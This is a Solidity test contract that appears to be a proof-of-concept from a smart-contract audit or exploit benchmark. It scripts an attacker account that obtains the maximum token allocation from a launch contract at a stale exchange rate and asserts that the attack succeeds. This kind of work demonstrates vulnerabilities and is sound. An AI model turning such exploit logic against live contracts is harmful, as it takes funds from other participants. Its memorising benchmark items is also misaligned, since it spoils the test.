// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _setupLaunchGroup();

        // user1 is funded by the base test with 2000 tokens; use it as the attacker.
        _attacker(user1);
        _measureToken(address(currency));

        _attackMaxParticipation();
    }

    function _attackMaxParticipation() private {
        uint256 tokenAmount = 2000 * 10 ** launch.tokenDecimals();
        bytes32 userId = keccak256("attacker-user");

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("attacker-participation"),
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();

        uint256 got = launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId);
        assertEq(got, tokenAmount, "attacker did not receive max allocation at stale rate");
    }
}
